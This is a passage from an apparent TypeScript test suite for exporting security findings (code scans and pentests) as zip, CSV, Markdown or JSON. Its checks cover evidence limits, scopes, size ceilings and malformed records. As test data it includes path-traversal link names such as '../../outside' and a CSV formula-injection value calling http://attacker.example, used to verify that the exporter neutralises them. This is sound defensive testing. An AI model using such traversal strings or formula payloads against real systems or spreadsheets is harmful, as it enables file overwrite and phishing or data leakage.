    expect(result.notes).toEqual(["1 linked request could not be read from the run, so it has no evidence file."]);
  });

  test("reads each run once, and no more than the limit of requests for one export, and says what it left out", async () => {
    const findings = Array.from({ length: 31 }, (_, index) => pentestFinding({ id: `P${index}`, linked_traffic: Array.from({ length: 5 }, (_, link) => linkTo(`x-${String(index * 5 + link).padStart(10, "0")}`)) }));
    const details = Object.fromEntries(findings.flatMap(finding => finding.linked_traffic!.map(link => [link.exchange, exchangeDetail(link.exchange)])));
    const { source, asked } = sourceOf([], findings, details);
    const result = await run(source, { format: "zip", scope: "all", evidenceFiles: true });
    expect(asked).toHaveLength(1);
    expect(asked[0]!.ids).toHaveLength(MAX_EVIDENCE_EXCHANGES);
    expect(result.notes).toEqual([`5 linked requests beyond the limit of ${MAX_EVIDENCE_EXCHANGES} for one export were left out of the evidence files.`]);
    expect(readExport(result.body).manifest.files.filter(file => file.kind === "evidence")).toHaveLength(MAX_EVIDENCE_EXCHANGES * 2);
  });

  test("a link whose name is not one of the engine's exchange identifiers never becomes a path in the archive", async () => {
    const hostile = proven({ linked_traffic: [{ ...linkTo(A), exchange: "../../outside" }, { ...linkTo(A), exchange: "x-00000000b2/../../x" }, linkTo(B)] });
    const { source, asked } = sourceOf([], [hostile], { [A]: exchangeDetail(A), [B]: exchangeDetail(B), "../../outside": exchangeDetail("../../outside") });
    const result = await run(source, { format: "zip", scope: "all", evidenceFiles: true });
    const { names } = readExport(result.body);
    expect(asked).toEqual([{ runId: RUN_ID, ids: [B] }]);
    expect(names.filter(name => name.includes("/evidence/")).map(name => name.split("/").slice(-2).join("/")).sort()).toEqual([`${B}/request.http`, `${B}/response.http`]);
    expect(names.every(name => !name.includes(".."))).toBe(true);
  });

  test("code findings have none, and an export of only code findings says why instead of staying silent", async () => {
    const codeOnly = await run(sourceOf([codeFinding()], []).source, { format: "zip", scope: "all", evidenceFiles: true });
    expect(codeOnly.notes).toEqual(["Evidence files come from pentests: no finding here is one, so there are none."]);
    const noLinks = await run(sourceOf([], [pentestFinding()]).source, { format: "zip", scope: "all", evidenceFiles: true });
    expect(noLinks.notes).toEqual(["No finding here has requests and responses the run kept, so there are no evidence files."]);
    const { manifest } = readExport(noLinks.body);
    expect(manifest.files.filter(file => file.kind === "evidence")).toEqual([]);
  });

  test("an install that cannot read the runs' requests says so", async () => {
    const { source } = sourceOf([], [proven()]);
    delete source.runExchanges;
    const result = await run(source, { format: "zip", scope: "all", evidenceFiles: true });
    expect(result.notes).toEqual(["The requests and responses the runs kept are not available in this install, so there are no evidence files."]);
  });

  test("without the option no request is read at all", async () => {
    const { source, asked } = sourceOf([], [proven()], { [A]: exchangeDetail(A) });
    const { names } = readExport((await run(source, { format: "zip", scope: "all" })).body);
    expect(asked).toEqual([]);
    expect(names.some(name => name.includes("/evidence/"))).toBe(false);
  });
});

describe("which findings are exported", () => {
  const code = [codeFinding({ id: "a", severity: "low" }), codeFinding({ id: "b", severity: "critical" }), codeFinding({ id: "d", validation: "rejected" }), codeFinding({ id: "e", status: "fixed" })];
  const pentest = [pentestFinding({ id: "P1" }), pentestFinding({ id: "P2", severity: "medium" })];

  test("a selection is exactly the findings named, whichever scan or run holds them, most severe first", async () => {
    const { source } = sourceOf(code, pentest);
    const found = await resolveFindings(source, { scope: "selected", keys: [`${SCAN_ID}:a`, pentest[1]!.key, `${SCAN_ID}:d`, `${SCAN_ID}:a`] });
    expect(found.map(finding => finding.id)).toEqual(["d", "P2", "a"]);
  });

  test("a key that names nothing stops the export instead of leaving the finding out", async () => {
    const { source } = sourceOf(code, pentest);
    await expect(resolveFindings(source, { scope: "selected", keys: [`${SCAN_ID}:a`, `${SCAN_ID}:gone`] })).rejects.toMatchObject({ status: 404, message: expect.stringContaining("The list has changed") });
    await expect(resolveFindings(source, { scope: "selected", keys: [`${PENTEST_ID}:${RUN_ID}:NOPE`] })).rejects.toBeInstanceOf(ExportError);
  });

  test("the filtered scope applies the list's filters, and all ignores them, both to the findings the page lists", async () => {
    const { source } = sourceOf(code, pentest);
    const ids = async (request: Parameters<typeof resolveFindings>[1]) => (await resolveFindings(source, request)).map(finding => finding.id);
    expect(await ids({ scope: "filtered", filter: { severity: "critical" } })).toEqual(["b", "P1"]);
    expect(await ids({ scope: "filtered", filter: { status: "closed" } })).toEqual(["e"]);
    expect(await ids({ scope: "filtered", filter: { rejected: true, status: "all", project: "code" } })).toEqual(["b", "d", "e", "a"]);
    expect(await ids({ scope: "filtered", filter: { project: "pentests" } })).toEqual(["P1", "P2"]);
    expect(await ids({ scope: "all" })).toEqual(["b", "P1", "e", "P2", "a"]);
  });

  test("within a scan or a run, only its findings are looked at", async () => {
    const { source } = sourceOf([...code, codeFinding({ id: "other", scanId: "1766500000000-zzz", key: "1766500000000-zzz:other" })], pentest);
    expect((await resolveFindings(source, { scope: "all", within: { scanId: SCAN_ID } })).map(finding => finding.id)).toEqual(["b", "e", "a"]);
    expect((await resolveFindings(source, { scope: "all", within: { scanId: "1766500000000-zzz" } })).map(finding => finding.id)).toEqual(["other"]);
    expect((await resolveFindings(source, { scope: "all", within: { pentestId: PENTEST_ID, runId: RUN_ID } })).map(finding => finding.id)).toEqual(["P1", "P2"]);
    expect((await resolveFindings(source, { scope: "filtered", filter: { severity: "medium" }, within: { pentestId: PENTEST_ID, runId: RUN_ID } })).map(finding => finding.id)).toEqual(["P2"]);
  });

  test("an install without pentesting exports code findings, and refuses a pentest run it does not have", async () => {
    const { source } = sourceOf(code, pentest);
    delete source.pentestFindings;
    delete source.runFindings;
    expect((await resolveFindings(source, { scope: "all" })).map(finding => finding.id)).toEqual(["b", "e", "a"]);
    await expect(resolveFindings(source, { scope: "all", within: { pentestId: PENTEST_ID, runId: RUN_ID } })).rejects.toMatchObject({ status: 404 });
    await expect(resolveFindings(source, { scope: "selected", keys: [pentest[0]!.key] })).rejects.toMatchObject({ status: 404 });
  });

  test("exporting changes none of the findings it read", async () => {
    const sources = sourceOf([secretCode()], [secretPentest()]);
    const frozen = structuredClone([secretCode(), secretPentest()]);
    for (const format of ["markdown", "zip", "csv", "json"] as const) await run(sources.source, { format, scope: "all", notes: true });
    expect([...(await sources.source.codeFindings()), ...(await sources.source.pentestFindings!())]).toEqual(frozen);
  });
});

describe("what an export refuses", () => {
  test("more findings than one export holds", async () => {
    const many = Array.from({ length: MAX_EXPORT_FINDINGS + 1 }, (_, index) => codeFinding({ id: `f${index}`, key: `${SCAN_ID}:f${index}` }));
    await expect(run(sourceOf(many, []).source, { format: "csv", scope: "all" })).rejects.toMatchObject({ status: 413, message: expect.stringContaining(`at most ${MAX_EXPORT_FINDINGS}`) });
    expect((await run(sourceOf(many.slice(0, MAX_EXPORT_FINDINGS), []).source, { format: "csv", scope: "all" })).count).toBe(MAX_EXPORT_FINDINGS);
  });

  test("a file larger than the ceiling, for each format", async () => {
    const { source } = sourceOf([codeFinding({ evidence: "x".repeat(5000) })], []);
    for (const format of ["markdown", "zip", "json"] as const) {
      await expect(run(source, { format, scope: "all" }, 2000)).rejects.toMatchObject({ status: 413, message: expect.stringContaining("larger than 2000 bytes") });
    }
    expect((await run(source, { format: "markdown", scope: "all", evidence: false }, 20_000)).count).toBe(1);
  });
});

describe("a record that is not as the types say", () => {
  test("one finding with a missing or a listed field does not stop the whole CSV", () => {
    const damaged = [
      pentestFinding({ id: "P1", remediation: undefined, impact: undefined } as unknown as Partial<PentestFindingRecord>),
      pentestFinding({ id: "P2", remediation: ["a,b", "=HYPERLINK(\"http://attacker.example\")"] } as unknown as Partial<PentestFindingRecord>),
      codeFinding({ id: "c1", summary: undefined, reason: undefined } as unknown as Partial<FindingRecord>),
    ];
    const rows = parseCsv(findingsCsv(damaged, { notes: false }));
    expect(rows).toHaveLength(4);
    const column = (name: (typeof CSV_COLUMNS)[number]) => CSV_COLUMNS.indexOf(name);
    expect(rows[1]![column("Remediation")]).toBe("");
    // A list is one line for each item; only the start of the cell can make it a formula, and it does not.
    expect(rows[2]![column("Remediation")]).toBe('a,b\n=HYPERLINK("http://attacker.example")');
    expect(rows[3]![column("Title")]).toBe("Orders are read without checking their owner");
  });
});
